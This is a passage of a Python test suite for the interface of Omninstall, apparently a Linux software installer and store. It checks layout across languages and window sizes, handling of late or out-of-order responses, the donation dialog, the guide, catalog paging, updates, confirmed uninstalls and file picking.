        ui.sleep(.3)
        self.assertEqual([len(ui.js("sent")), ui.js("asked.length")], [1, 0])
        self.assertEqual(end("done"), ["¿No va bien? Ábrelo en Windows de verdad"])
        self.assertEqual(end("failed", why={"es": "faltan 40 GB <b>", "en": "40 GB short"}), [])
        self.assertIn("Windows de verdad: faltan 40 GB <b>", ui.js("$('job-result').textContent"))
        self.assertEqual(end("done", why={"es": "no", "en": "no"}), [])
        self.assertNotIn("Windows de verdad", ui.js("$('job-result').textContent"))
        self.assertEqual(ui.errors(), [])

    def test_sin_memoria_en_el_navegador(self):
        """A browser that forbids what pages remember (localStorage) left Omninstall blank."""
        forbid = "for (const k of ['localStorage', 'sessionStorage']) Object.defineProperty(window, k, { get() { throw new DOMException('no', 'SecurityError'); } });"
        with unittest.mock.patch.object(self.R, "WATCH", self.R.WATCH + forbid):
            ui = self.ready(self.R.UI(self.url(), (900, 700)))
        self.assertEqual(ui.js("(() => { try { return !!localStorage; } catch (e) { return e.name; } })()"), "SecurityError")
        ui.js(HUSH)
        self.speak(ui, "es" if ui.js("LANG") == "en" else "en")
        self.assertEqual(ui.js("KEPT.get('lang') === LANG"), True)
        self.assertEqual(ui.errors(), [])

    def test_respuestas_que_llegan_tarde(self):
        """The store behind the card of a pasted link, the result of a job that ends while a file is copied, and lists asked for twice."""
        ui = self.ready(self.R.UI(self.url(), (1000, 700)))
        ui.js(HUSH)
        ui.js("(window.real = api, window.late = [], 1)")
        ui.js("api = (m, p, b) => p.startsWith('/api/search') ? Promise.resolve({link: {id: 'x', kind: 'link', name: 'enlace', routes: [], ready: true}}) : real(m, p, b), 1")
        ui.js("search('https://example.org/x'), 1")
        self.assertTrue(ui.wait("$('detail').open && document.querySelectorAll('#store-grid .card').length > 3"))
        ui.js("$('detail').close()")
        ui.js("(go('home'), go('store'), 1)")
        ui.sleep(.6)
        self.assertFalse(ui.js("$('detail').open"), "the card came back on its own")
        # a job that ends while a big file is being copied keeps its result on screen
        ui.js("api = (m, p, b) => p === '/api/local' ? Promise.resolve({}) : real(m, p, b), 1")
        ui.js("(window.XMLHttpRequest = class { constructor() { window.up = this; this.upload = {}; } open() {} setRequestHeader() {} send() {} }, 1)")
        ui.js("useFile({name: 'a.deb', size: 9}), 1")
        self.assertTrue(ui.wait("window.up && !$('job').hidden"))
        ui.js("(finish({state: 'failed', error: {es: 'motivo', en: 'motivo'}}), up.responseText = '{}', up.onload(), 1)")
        self.assertFalse(ui.js("$('job').hidden"))
        self.assertIn("motivo", ui.js("$('job-result').textContent"))
        # the first answer comes after the second one: it is old
        for load, path, sel in (("loadApps()", "/api/apps", "#apps-grid"), ("loadRemove(true)", "/api/inventory", "#rm-omninstall")):
            ui.js(f"api = (m, p, b) => p.startsWith('{path}') ? new Promise((ok) => late.push(ok)) : real(m, p, b), 1")
            ui.js(f"(late.length = 0, {load}, {load}, 1)")
            app = "{{id: 'x', name: '{0}', kind: 'native', programs: [], bytes: 0}}"
            reply = "({{apps: [{0}], components: {{}}, omninstall: [{0}], pc: []}})"
            for n, name in ((1, "nueva"), (0, "vieja")):
                ui.js(f"late[{n}]({reply.format(app.format(name))}), 1")
                ui.sleep(.2)
            self.assertIn("nueva", ui.js(f"document.querySelector('{sel}').textContent"), load)
        self.assertEqual(ui.errors(), [])

    def test_se_dibuja_en_todos_los_tamanos_y_sin_errores(self):
        ui = self.ready(self.R.UI(self.url(), (420, 700)))
        ui.sleep(1)
        ui.js(HUSH)
        for size in ((420, 700), (1000, 640), (1240, 820)):
            ui.resize(*size)
            for v in self.VIEWS:
                ui.js(f"go('{v}')")
                ui.sleep(.4)
                self.assertTrue(ui.wait("document.querySelector('.view.on').innerText.trim().length > 20"), v)
                self.assertLessEqual(ui.js("document.documentElement.scrollWidth - innerWidth"), 0, f"{v} {size}")
                self.assertLessEqual(ui.js("$('tabs').scrollWidth - $('tabs').clientWidth"), 0, f"a tab out of sight {size}")
                self.assertNotIn("[object", ui.js("document.body.textContent"), v)
            ui.js("go('home')")
            ui.sleep(.4)
            self.assertGreater(ui.colours(TMP / "ui.png"), 20)
            self.assertEqual(ui.errors(), [])

    def test_se_dibuja_en_cada_idioma(self):
        """Longer words, other alphabets and Arabic from right to left: nothing is cut off, nothing stays in English and there are no errors."""
        ui = self.ready(self.R.UI(self.url(), (420, 700)))
        ui.js(HUSH)
        # what goes past an edge of the window, except what has a scroll of its own
        out = ("[...document.querySelectorAll('.top *, .view.on *')].filter(e => { const r = e.getBoundingClientRect(); return r.width && !e.closest('pre, .log')"
               " && (r.right > innerWidth + 1 || r.left < -1); }).map(e => e.tagName + '.' + e.className + ' ' + e.textContent.slice(0, 40))")
        for lang in ("de", "ru", "ar", "hi", "ja", "pt", "fr", "it", "ko", "zh"):
            for size in ((420, 700), (900, 640)) if lang in ("de", "ru", "ar") else ((420, 700),):
                ui.resize(*size)
                self.speak(ui, lang)
                self.assertEqual(ui.js("[document.documentElement.dir, getComputedStyle(document.body).direction]"), ["rtl", "rtl"] if lang == "ar" else ["ltr", "ltr"])
                for v in self.VIEWS if lang in ("de", "ar") else ("home", "drivers", "guide"):
                    ui.js(f"go('{v}')")
                    self.assertTrue(ui.wait("document.querySelector('.view.on').innerText.trim().length > 20"), v)
                    self.assertEqual(ui.js(out), [], f"{lang} {v} {size}")
                    self.assertEqual(ui.js("document.documentElement.scrollWidth <= innerWidth || " + out.replace("'.top *, .view.on *'", "'body *'")), True, f"{lang} {v} {size}")
                same = ui.js("[...document.querySelectorAll('[data-t]')].filter(e => e.textContent === S.en[e.dataset.t] && S.en[e.dataset.t] !== S[LANG][e.dataset.t]).map(e => e.dataset.t)")
                self.assertEqual(same, [], lang)
        rows = "Object.values([...$('tabs').children].reduce((a, e) => { const y = Math.round(e.getBoundingClientRect().top); a[y] = (a[y] || 0) + 1; return a; }, {}))"
        badges = "(['upd-badge', 'drv-badge'].forEach((b, i) => { $(b).hidden = false; $(b).textContent = i ? '12' : '128'; }), "   # they come late: the widest case, always
        for width, shape in ((900, "grid"), (1222, "flex"), (1240, "flex")):   # 1222: the narrowest in one line (1201 and the scroll bar)
            ui.resize(width, 700)
            self.assertEqual(ui.js("getComputedStyle($('tabs')).display"), shape, width)
            for lang in i18n.NAMES:
                self.speak(ui, lang)
                self.assertLessEqual(ui.js(badges + "$('tabs').scrollWidth - $('tabs').clientWidth)"), 0, f"a tab out of sight: {lang} {width}")
                self.assertEqual(ui.js(rows), [9], f"a tab alone in its row: {lang} {width}")
        self.assertEqual(ui.errors(), [])

    def test_buscadores_centrados(self):
        """Every search box, and what stands alone below it, in the middle of the page, whatever the size of the window."""
        off = ("(s => { const r = document.querySelector(s).getBoundingClientRect(), a = $('app').getBoundingClientRect();"
               " return r.width ? Math.abs((r.left + r.right) - (a.left + a.right)) / 2 : 999; })")
        ui = self.ready(self.R.UI(self.url(), (420, 700)))
        ui.js(HUSH)
        for size in ((420, 700), (1000, 640), (1240, 820), (1600, 900)):
            ui.resize(*size)
            for v, what in (("home", ("#search-form", "#drop", ".foot")), ("store", ("#search-form", "#cats", "#store-note")), ("remove", ("#v-remove .inline-form",)),
                            ("diagnose", ("#diag-form", "#diag-out > *", "#v-diagnose h2")), ("guide", ("#guide", "#v-guide h2"))):
                ui.js(f"go('{v}')")
                if v == "store":
                    ui.js("$('store-note').textContent = 'x', 1")
                if v == "diagnose":
                    ui.js("$('diag').value = 'python3', $('diag-form').requestSubmit()")
                    self.assertTrue(ui.wait("document.querySelector('#diag-out .diag')", 20))
                for sel in what:
                    self.assertLess(ui.js(f"{off}('{sel}')"), 3, f"{sel} {size}")
                out = "[...document.querySelectorAll('.top *, .view.on .head-row *, .view.on .inline-form *')].filter(e => e.getBoundingClientRect().right > innerWidth).length"
                self.assertEqual(ui.js(out), 0, f"{v} {size}: cut off at the right")
            tabs = "[...$('tabs').children].map(e => e.getBoundingClientRect())"
            self.assertLess(ui.js(f"(t => Math.abs(Math.min(...t.map(r => r.left)) + Math.max(...t.map(r => r.right)) - document.documentElement.clientWidth) / 2)({tabs})"), 3, size)

    def test_sin_servidor_lo_dice(self):
        """If Omninstall closes behind the window, each tab says so: none stays loading or blank."""
        ui = self.ready(self.R.UI(self.url()))
        ui.sleep(1)
        ui.js(HUSH)
        ui.js("window.fetch = () => Promise.reject(new TypeError('Load failed')), 1")
        for v in ("apps", "remove", "updates", "clean"):
            ui.js(f"go('{v}')")
            ui.sleep(.5)
            self.assertGreater(ui.js("document.querySelector('.view.on').innerText.trim().length"), 20, v)
            self.assertEqual(ui.js("document.querySelectorAll('.view.on .ghost, .view.on .spin').length"), 0, v)
        self.assertEqual(ui.errors(), [])

    def test_activar_el_aislamiento_desde_la_ficha(self):
        """Without isolation nobody looks inside a .7z: the card says so, its button turns it on and the card is read again."""
        z = TMP / "Programa.7z"
        z.write_bytes(b"7z\xbc\xaf\x27\x1c" + b"\0" * 60)
        on, asked = [], []
        with unittest.mock.patch.object(jail, "bwrap", lambda: "/usr/bin/bwrap" if on else None), unittest.mock.patch.object(formats, "seven_zip", lambda: "/usr/bin/7z"), \
                unittest.mock.patch.object(formats, "boxed", lambda a, *k: ["true"]), unittest.mock.patch.object(system, "box_on", lambda c: (asked.append(1), on.append(1))), \
                unittest.mock.patch.object(server, "find_local", lambda n, s: z):
            ui = self.ready(self.R.UI(self.url(), (1000, 640)))
            ui.sleep(1)
            ui.js(HUSH)
            ui.js("api('POST', '/api/local', {name: 'Programa.7z', size: 66}).then((s) => showSubject(s)), 1")
            self.assertTrue(ui.wait("document.querySelector('#detail[open] .banner button')"))
            self.assertIn("🔒", ui.js("document.querySelector('#detail .banner').innerText"))
            self.assertEqual(asked, [])                                  # never on its own
            ui.js("document.querySelector('#detail .banner button').click()")
            self.assertTrue(ui.wait("$('detail').open && !document.querySelector('#detail .banner button')"))
            self.assertEqual(asked, [1])
            self.assertEqual(ui.errors(), [])

    def test_ventana_de_donaciones(self):
        """It opens by itself, folded; the button opens it whole; «Do not show again» silences it for a month, never the button."""
        self.addCleanup(core.settings, donate_hidden=False)
        core.settings(donate_hidden=False)
        ui = self.ready(self.R.UI(self.url(), (1000, 640)))
        self.assertTrue(ui.wait("$('donate').open", 10))
        self.assertFalse(ui.js("$('donate-more').open"))
        self.assertEqual(ui.js("$('donate-go').href"), core.DONATE_URL)
        self.assertTrue(ui.js("(DEAF = performance.now() + 1000, $('donate-later').click(), $('donate').open)"), "a click meant for what was under it")
        ui.js("$('donate').close()")
        self.assertEqual(ui.js("(BUSY = false, donateByItself(), [$('donate').open, DEAF > performance.now()])"), [True, True])
        ui.sleep(1.2)
        ui.js("$('donate-later').click()")
        ui.sleep(.3)
        self.assertFalse(core.settings()["donate_hidden"])          # closed without the tick: next time it asks again
        ui.js("$('donate-btn').click()")
        self.assertTrue(ui.js("$('donate').open && $('donate-more').open"))
        self.assertTrue(ui.wait("document.querySelector('.don-more img').naturalWidth === 420", 10))
        self.assertEqual(ui.js("$('donate').scrollWidth - $('donate').clientWidth"), 0)
        ui.js("(window.copied = [], navigator.clipboard.writeText = (s) => (copied.push(s), Promise.resolve()), document.querySelectorAll('[data-copy]').forEach((b) => b.click()), 1)")
        self.assertEqual(ui.js("copied"), ui.js("[...document.querySelectorAll('[data-copy]')].map((b) => b.parentNode.querySelector('code').textContent)"))
        self.assertEqual(len(ui.js("copied")), 7)
        ui.js("$('donate-never').click()")
        ui.js("$('donate-close').click()")
        ui.sleep(.5)
        self.assertEqual(core.donate_state(), (True, False))
        self.assertEqual(ui.errors(), [])
        ui = self.ready(self.R.UI(self.url(), (1000, 640)))
        ui.sleep(2)
        self.assertFalse(ui.js("$('donate').open"))                 # ticked: quiet…
        ui.js("$('donate-btn').click()")
        self.assertTrue(ui.js("$('donate').open && $('donate-never').checked"))   # …and the button still works
        core.settings(donate_hidden=time.time() - 31 * 86400)       # a month later
        ui = self.ready(self.R.UI(self.url(), (1000, 640)))
        self.assertTrue(ui.wait("$('donate').open", 10))
        ui.js(HUSH)
        ui.sleep(.5)
        self.assertEqual(core.donate_state(), (True, False))        # closed as it came: another month
        core.settings(donate_hidden=False)
        for touch in ("dispatchEvent(new KeyboardEvent('keydown', { key: 'a' }))", "document.body.dispatchEvent(new Event('pointerdown', { bubbles: true }))", "follow({ id: 'x', title: 'Uno' })"):
            ui = self.ready(self.R.UI(self.url(), (1000, 640)))
            ui.js(f"({touch}, donateByItself(), 1)")                # already doing something: it can wait
            self.assertFalse(ui.js("$('donate').open"), touch)

    def test_guia(self):
        """The guide is part of the window, in both languages, and only teaches commands that exist."""
        ui = self.ready(self.R.UI(self.url()))
        ui.sleep(1)
        ui.js(HUSH)
        cli = (ROOT / "bin/omninstall").read_text()
        cmds = set(re.search(r"cmds = \{(.+)\}", cli)[1].replace('"', "").split(", "))
        cmds = {c.split(":")[0] for c in cmds}
        heads = []
        ui.js("go('guide')")
        for lang in ("es", "en"):
            self.speak(ui, lang)
            ui.sleep(.3)
            taught = ui.js("[...document.querySelectorAll('#guide code')].map((c) => c.textContent)")
            self.assertGreaterEqual(len(taught), 8)
            for c in taught:
                if c.startswith("curl "):   # how to bring Omninstall itself up to date: the line of the README, letter by letter
                    self.assertIn(f"\n{c}\n", (ROOT / "README.md").read_text("utf-8"))
                    continue
                self.assertEqual(c.split()[0], "omninstall")
                self.assertIn(c.split()[1], cmds, c)
                for option in re.findall(r"--[a-z-]+", c):
                    self.assertIn(option, cli)
            heads.append(ui.js("document.querySelectorAll('#guide details').length"))
        self.assertEqual(heads[0], heads[1])
        self.assertEqual(ui.js("$('ver').textContent"), core.VERSION)
        self.assertEqual(ui.errors(), [])

    def test_manual(self):
        """P52: from the start page to the manual, chapter after chapter, its search, its buttons, and nothing out of the window in any language."""
        ui = self.ready(self.R.UI(self.url(), (420, 700)))
        ui.js(HUSH)
        opened = "[...document.querySelectorAll('#guide details')].filter((d) => d.open && !d.hidden).map((d) => d.id)"
        find = "((q) => { $('gd-find').value = q; $('gd-find').dispatchEvent(new Event('input')); return " + opened + "; })"
        self.speak(ui, "es")
        ui.js("(document.querySelector('.first-time button').click(), 1)")
        self.assertTrue(ui.js("$('v-guide').classList.contains('on')"))
        self.assertEqual(ui.js(opened), ["gd-what"])
        self.assertEqual(ui.js("document.querySelectorAll('#gd-window .map > div').length"), ui.js("document.querySelectorAll('#gd-window ol > li').length"))
        ui.js("(document.querySelector('#gd-what .turn .primary').click(), 1)")   # «Next» opens the following one and leaves the keyboard in it
        self.assertEqual(ui.js("[$('gd-window').open, document.activeElement.parentElement.id]"), [True, "gd-window"])
        ids = ui.js("[...document.querySelectorAll('#guide details')].map((d) => d.id)")
        self.assertEqual(ui.js("[...document.querySelectorAll('#guide details')].filter((d) => d.querySelector('.turn .primary')).length"), len(ids) - 1)
        self.assertIn("gd-first", ui.js(find + "('contraseña')"))
        self.assertEqual(ui.js(find + "('CONTRASEÑA')"), ui.js(find + "('contrasena')"))
        self.assertEqual(ui.js(find + "('<img src=x>')"), [])
        self.assertFalse(ui.js("$('gd-none').hidden"))
        self.assertEqual(ui.js(find + "('')"), ["gd-what"])
        for view in self.VIEWS[:-1]:   # each screen, from its own chapter
            ui.js(f"(go('guide'), openLesson('{view}'), document.querySelector('#gd-{view} .turn button').click(), 1)")
            self.assertTrue(ui.js(f"$('v-{view}').classList.contains('on')"), view)
        ui.js("go('guide')")
        out = ("[...document.querySelectorAll('#v-guide *')].filter((e) => { const r = e.getBoundingClientRect(); return r.width && (r.right > innerWidth + 1 || r.left < -1); })"
               ".map((e) => e.tagName + ' ' + e.textContent.slice(0, 50))")
        for lang in i18n.NAMES:
            self.speak(ui, lang)
            ui.js("(document.querySelectorAll('#guide details').forEach((d) => { d.open = true; }), 1)")
            self.assertEqual(ui.js("[...document.querySelectorAll('#guide details')].map((d) => d.id)"), ids, lang)
            for width in (420, 900):
                ui.resize(width, 700)
                self.assertEqual(ui.js(out), [], f"{lang} {width}")
            self.assertNotRegex(ui.js("$('guide').textContent"), r"\{@?\w|undefined|\[\[|\ue000", lang)
        self.assertEqual(ui.errors(), [])

    def test_catalogo_por_sistemas(self):
        """P50: a tab for each system with everything it has, more pages, its categories, and searching only in it."""
        import catalog
        rows = {"linux": [["org.x.Musica", "Música <b>", "s", "", ["media"], True, [system.ARCH]]], "android": [], "appimage": [], "apple": [["mia", "Mía", "d", ["games"], ""], ["otra", "Otra", "d", [], ""]],
                "windows": [[f"Casa.App{i}", f"Programa {i:03}", "", "1", ["games"] if i < 2 else []] for i in range(100)]}
        catalog.KEPT.clear()
        self.addCleanup(catalog.KEPT.clear)
        find = {k: (lambda q, k=k: [store.card("windows", r) for r in rows["windows"] if q in r[1]] if k == "winget" else []) for k in (*store.SOURCES, *store.MORE)}
        with unittest.mock.patch.object(catalog, "rows", lambda what: rows[what]), unittest.mock.patch.multiple(store, SOURCES={k: find[k] for k in store.SOURCES}, MORE={k: find[k] for k in store.MORE}):
            ui = self.ready(self.R.UI(self.url(), (420, 800)))
            ui.js(HUSH)
            ui.js("go('store')")
            cards = "document.querySelectorAll('#store-grid .page:nth-child(%d) .card').length"
            press = lambda css: ui.js(f"(document.querySelector({json.dumps(css)}).click(), 1)")
            press("#oses [data-os=windows]")
            own = len(store.picks("windows"))
            self.assertTrue(ui.wait(f"{cards % 1} === {48 + own}", 20), ui.seen())
            self.assertIn("100", ui.js("$('store-note').textContent"))
            self.assertTrue(ui.js("[...document.querySelectorAll('#store-grid .ico.letter')].some((i) => i.textContent === 'P')"))   # no icon there: its initial
            for page, n, more in ((2, 48, True), (3, 4, False)):
                press("#store-more")
                self.assertTrue(ui.wait(f"{cards % page} === {n}", 20), page)
                self.assertEqual(ui.js("!$('store-more').hidden"), more)
            self.assertTrue(ui.js("document.documentElement.scrollWidth <= innerWidth"), "wider than the window")
            press("#cats [data-c=games]")
            self.assertTrue(ui.wait(f"{cards % 1} === 2 && $('store-more').hidden", 20), ui.seen())
            press("#oses [data-os=linux]")
            self.assertTrue(ui.wait("$('store-grid').textContent.includes('Música <b>')", 20), ui.seen())
            ui.js("(search('Programa 00'), 1)")
            self.assertTrue(ui.wait(f"{cards % 1} === 10", 20), ui.seen())
            press("#oses [data-os=android]")
            self.assertTrue(ui.wait("OS === 'android' && document.querySelectorAll('#store-grid .card').length === 0", 20), ui.seen())
            press("#oses [data-os='']")
            self.assertTrue(ui.wait(f"{cards % 1} === 10", 20), ui.seen())   # the same words, in every system again
            self.assertEqual(ui.errors(), [])

    def test_actualizar_las_apps_propias(self):
        """Each app that Omninstall brought says from which version to which, with its own button; «Update everything» does them one by one."""
        ui = self.ready(self.R.UI(self.url(), (420, 800)))
        ui.js(HUSH)
        ui.js("""(window.sent = [], window.api = (m, path, body) => {
            if (m === 'POST') { sent.push(body || null); return Promise.resolve({ id: 'j' + sent.length, title: 'x' }); }
            return Promise.resolve(path === '/api/updates' ? { system: [], flatpak: [], snap: [], apps: [{ id: 'a', name: 'Uno <i>', old: '1', new: '2' }, { id: 'b', name: 'Dos', old: '', new: '3' }], total: 2, manager: 'apt' }
                                                           : { state: 'running', steps: [], lines: [], index: 0, next: 0 });
        }, go('updates'), 1)""")
        self.assertTrue(ui.wait("document.querySelectorAll('.upd-app').length === 2", 10), ui.seen())
        self.assertIn("Uno <i>", ui.js("document.querySelector('.upd-app').textContent"))
        self.assertIn("1 → 2", ui.js("document.querySelector('.upd-app').textContent"))
        ui.js("(document.querySelector('.upd-app button').click(), 1)")
        self.assertTrue(ui.wait("sent.length === 1", 5))
        ui.js("(updateAll(), 1)")
        self.assertTrue(ui.wait("sent.length === 3", 5))
        self.assertEqual(ui.js("sent"), [{"app": "a"}, {"app": "a"}, {"app": "b"}])   # the system has nothing new: no password for it
        self.assertEqual(ui.errors(), [])

    def test_trabajos_en_la_ventana(self):
        """Two jobs: each has the panel in its turn. When one ends, the tab on screen is read again. If nobody answers, it says so."""
        ui = self.ready(self.R.UI(self.url()))
        ui.sleep(1)
        ui.js(HUSH)
        ui.js("""(window.asked = [], window.states = {a: "running", b: "queued"}, window.realApi = api, window.api = (m, path, body) => {
            const id = (path.match(/^\\/api\\/jobs\\/(\\w+)/) || [])[1];
            if (id) return window.dead ? Promise.reject(new Error("nadie")) : Promise.resolve({ state: states[id], steps: [], lines: [], index: 0, next: 0, error: "roto" });
            asked.push(path);
            return Promise.resolve({ items: [], leftovers: [], system: [], flatpak: [], total: 0 });
        }, 1)""")
        ui.js("(go('updates'), follow({id: 'a', title: 'Trabajo A'}), follow({id: 'b', title: 'Trabajo B'}), asked.length = 0, 1)")
        ui.sleep(.3)
        self.assertEqual(ui.js("$('job-name').textContent"), "Trabajo A")
        ui.js("(states.a = 'failed', 1)")
        self.assertTrue(ui.wait("$('job-name').textContent === 'Trabajo B'", 10))
        self.assertIn("Trabajo A: roto", ui.js("$('toast').textContent"))
        self.assertIn("/api/updates", ui.js("asked"))
        ui.js("(asked.length = 0, go('clean'), states.b = 'done', 1)")
        self.assertTrue(ui.wait("!$('job-close').hidden", 10))
        self.assertEqual(ui.js("asked.filter((x) => !x.startsWith('/api/picks'))"), ["/api/clean", "/api/clean"])
        self.assertTrue(ui.js("asked.some((x) => x.startsWith('/api/picks'))"))   # what has just been installed gets its tick in the store
        self.assertTrue(ui.js("$('clean-run').disabled"))   # nothing to clean, nothing to press
        self.assertIn(ui.js("$('upd-run').textContent"), ("🔄 Buscar actualizaciones", "🔄 Look for updates"))
        ui.js("(dead = true, follow({id: 'a', title: 'Trabajo A'}), current.fails = 19, 1)")
        self.assertTrue(ui.wait("$('job').classList.contains('failed')", 10))
        self.assertIn("nadie", ui.js("$('job-result').textContent"))
        self.assertEqual(ui.errors(), [])

    def test_quitar_el_office_que_ya_estaba(self):
        """It is found by «office», what goes is said, and nothing is sent until the person says yes."""
        ui = self.ready(self.R.UI(self.url(), (440, 700)))
        ui.sleep(1)
        ui.js(HUSH)
        ui.js("""(window.office = { id: "menu:o", name: "Microsoft 365 (Office)", kind: "menu", kept: true, office: true, source: { es: "Office", en: "Office" }, programs: ["Microsoft Word 365", "Microsoft Excel 365"], bytes: 0 },
            INV = { omninstall: [], pc: [office, { id: "pkg:x", name: "Otra", kind: "pkg", programs: [], bytes: 0 }] }, $("rm-filter").value = "office", drawRemove(),
            window.sent = [], window.api = async (m, path, body) => { sent.push([path, body || null]); return path.endsWith("preview")
              ? { token: "t", item: office, removes: ["winecx"], main: [], goes: ["winecx", "/casa/.Microsoft_Office_365 (4 GB)"], warn: { es: "OJO", en: "OJO" }, extra: [], leftovers: [], commands: [], confirm: true } : new Promise(() => 0); }, 1)""")
        self.assertEqual(ui.js("[...document.querySelectorAll('#rm-pc .rm-row b')].map((b) => b.textContent)"), ["Microsoft 365 (Office)"])
        ui.js("($('rm-pc').querySelector('button').click(), 1)")
        self.assertTrue(ui.wait("$('un-body').textContent.includes('/casa/.Microsoft_Office_365 (4 GB)')"))
        self.assertIn("OJO", ui.js("$('un-body').textContent"))
        ui.js("(window.confirm = (m) => { window.asked = m; return false; }, $('un-body').querySelector('.btn.primary').click(), 1)")
        ui.sleep(.2)
        self.assertIn("Microsoft 365 (Office)", ui.js("asked"))
        self.assertEqual(ui.js("sent.filter((x) => x[0].includes('uninstall')).length"), 1)   # «no»: only the preview was asked for
        ui.js("(window.confirm = () => true, $('un-body').querySelector('.btn.primary').click(), 1)")
        ui.sleep(.2)
        self.assertEqual(ui.js("sent.filter((x) => x[0].includes('uninstall')).pop()"), ["/api/uninstall/run", {"token": "t", "leftovers": [], "orphans": False, "confirmed": True}])
        self.assertEqual(ui.errors(), [])

    def test_respuestas_en_desorden(self):
        """Slow answers come back in any order: the sheet on screen, and what its button does, are always the last thing asked for."""
        ui = self.ready(self.R.UI(self.url(), (440, 700)))
        ui.sleep(1)
        ui.js(HUSH)
        ui.js("""(window.showDonate = () => 0, window.sent = [], window.open_ = [], window.api = (m, path, body) => new Promise((ok, bad) => { sent.push([path, body || null]); open_.push({ path, body, ok, bad }); }),
            window.answer = (n, d) => { const x = open_.filter((o) => o.key === n || (o.body && (o.body.id === n || o.body.name === n)) || o.path === n)[0]; open_.splice(open_.indexOf(x), 1); x.ok(d); },
            window.prev = (n) => ({ token: "t-" + n, item: { name: n, kind: "pkg" }, removes: [], main: [n], goes: [n], extra: [], leftovers: [], commands: [], confirm: false }), 1)""")
        # the uninstaller: A is slow, the user closes it and asks for B
        ui.js("(openUninstall('A'), $('unsheet').close(), openUninstall('B'), answer('B', prev('B')), 1)")
        self.assertTrue(ui.wait("$('un-body').textContent.includes('B')"))
        ui.js("(answer('A', prev('A')), 1)")
        ui.sleep(.2)
        self.assertTrue(ui.js("$('un-body').querySelector('h2').textContent.endsWith(' B')"))
        self.assertTrue(ui.js("$('unsheet').getAttribute('aria-label').endsWith(' B')"))
        ui.js("($('un-body').querySelector('.btn.primary').click(), 1)")
        self.assertEqual(ui.js("sent.pop()")[1]["token"], "t-B")
        ui.js("$('unsheet').close()")
        # the sheet of an app: the same, and a file that took long waits for its turn
        ui.js("""(window.sub = (n) => ({ id: n, name: n, routes: [{ id: "r", title: "x", note: "x", level: "best" }], ready: true }),
            window.card = (n) => ({ name: n, refs: [n], summary: n }), openRefs(card('A')), openRefs(card('B')), answer('B', sub('B')), 1)""")
        self.assertTrue(ui.wait("$('detail').open"))
        ui.js("(answer('A', sub('A')), showFile(sub('F'.repeat(300))), 1)")
        ui.sleep(.2)
        self.assertEqual(ui.js("$('detail-body').querySelector('h2').textContent"), "B")
        ui.js("($('detail-body').querySelector('.route .btn').click(), 1)")
        self.assertEqual(ui.js("sent.pop()")[1]["subject"], "B")
        ui.js("$('detail').close()")
        self.assertTrue(ui.wait("$('detail').open && $('detail-body').querySelector('h2').textContent.startsWith('FFF')"))
        self.assertLessEqual(ui.js("$('detail').scrollWidth - $('detail').clientWidth"), 0)   # 300 letters without a space
        ui.js("$('detail').close()")
        # nor does that name make the page wider: in the store, and among what can be uninstalled
        wide = "document.documentElement.scrollWidth - innerWidth"
        ui.js("(go('store'), fillGrid($('store-grid'), [{ name: 'F'.repeat(300), refs: ['x'], summary: 'F'.repeat(300), emoji: 'x' }]), 1)")
        self.assertEqual(ui.js("$('store-grid').querySelector('b').textContent.length"), 300)
        self.assertLessEqual(ui.js(wide), 0)
        ui.js("(go('remove'), window.was = INV, INV = { omninstall: [], pc: [{ id: 'f', name: 'F'.repeat(300), kind: 'deb', source: 'F'.repeat(300), kept: true, programs: [] }] }, drawRemove(), INV = was, 1)")
        self.assertEqual(ui.js("$('rm-pc').querySelector('b').textContent.length"), 300)
        self.assertLessEqual(ui.js(wide), 0)
        # cleaning: what was unticked stays so when the list is read again
        clean = "{ items: [{ id: 'trash', title: 'T', detail: '' }, { id: 'apt', title: 'A', detail: '' }], leftovers: [] }"
        ui.js(f"(go('clean'), answer('/api/clean', {clean}), 1)")
        self.assertTrue(ui.wait("document.querySelector('#clean-list [value=trash]')"))
        ui.js(f"(document.querySelector('#clean-list [value=trash]').click(), loadClean(), answer('/api/clean', {clean}), 1)")
        ui.sleep(.2)
        self.assertEqual(ui.js("[...document.querySelectorAll('#clean-list input')].map((i) => i.checked)"), [False, True])
        # the card that opened a sheet has the focus again when it closes
        ui.js("(go('store', false), fillGrid($('store-grid'), [card('C')]), $('store-grid').querySelector('.card').focus(), $('store-grid').querySelector('.card').click(), $('store-grid').querySelector('.card').click(), 1)")
        self.assertEqual(ui.js("open_.filter((o) => o.body?.name === 'C').length"), 1)   # a double click asks once
        ui.js("(answer('C', sub('C')), 1)")
        self.assertTrue(ui.wait("$('detail').open"))
        ui.js("$('detail').close()")
        self.assertTrue(ui.wait("document.activeElement.classList.contains('card')", 5))
        # a job that waits its turn is in sight and can be cancelled
        ui.js("(follow({ id: 'a', title: 'Uno' }), follow({ id: 'b', title: 'Dos' }), 1)")
        self.assertIn("Dos", ui.js("$('job-queue').textContent"))
        ui.js("($('job-queue').querySelector('button').click(), 1)")
        self.assertEqual(ui.js("sent.pop()[0]"), "/api/jobs/b/cancel")
        ui.js("(answer('/api/jobs/b/cancel', {}), 1)")
        self.assertTrue(ui.wait("!$('job-queue').childElementCount && !WAITING.length", 5))
        self.assertEqual(ui.errors(), [])

    def test_elegir_un_archivo_en_su_ventana(self):
        """P53: the file chooser came out behind the window. Omninstall's window opens its own one, on top of it; a browser asks the server."""
        f, asked = TMP / "un ñ «app».deb", []
        make_deb(f, "Package: app\nVersion: 1\nArchitecture: all\nDescription: x\n")

        class Chooser:
            def __init__(self, **k):
                asked.append(k)

            def run(self):
                return self_.R.Gtk.ResponseType.ACCEPT if len(asked) == 1 else self_.R.Gtk.ResponseType.CANCEL

            def get_filename(self):
                return str(f)

            def destroy(self):
                pass
        self_ = self
        with unittest.mock.patch.object(self.R.Gtk, "FileChooserNative", Chooser), unittest.mock.patch.object(server, "pick_file", side_effect=AssertionError):
            ui = self.ready(self.R.own_window(self.url()))
            ui.js("(window.showDonate = () => 0, pickFile(), 1)")
            self.assertTrue(ui.wait("$('detail').open && $('detail').textContent.includes('app')", 10))
            self.assertIs(asked[0]["transient_for"], ui.win)
            self.assertTrue(asked[0]["modal"])
            ui.js("($('detail').close(), pickFile(), 1)")   # and «Cancel» is no error
            self.assertTrue(ui.wait("!PICKING", 10))
            self.assertEqual(len(asked), 2)
            self.assertFalse(ui.js("$('detail').open"))
        with unittest.mock.patch.object(server, "pick_file", lambda: str(f)):
            ui = self.ready(self.R.UI(self.url()))
            ui.js("(window.showDonate = () => 0, pickFile(), 1)")
            self.assertTrue(ui.wait("$('detail').open", 10))
            self.assertEqual(ui.errors(), [])

    def test_la_ventana_de_omninstall_vuelve_si_el_motor_muere(self):
        ui = self.ready(self.R.own_window(self.url()))
        self.assertGreater(ui.colours(TMP / "w.png"), 20)
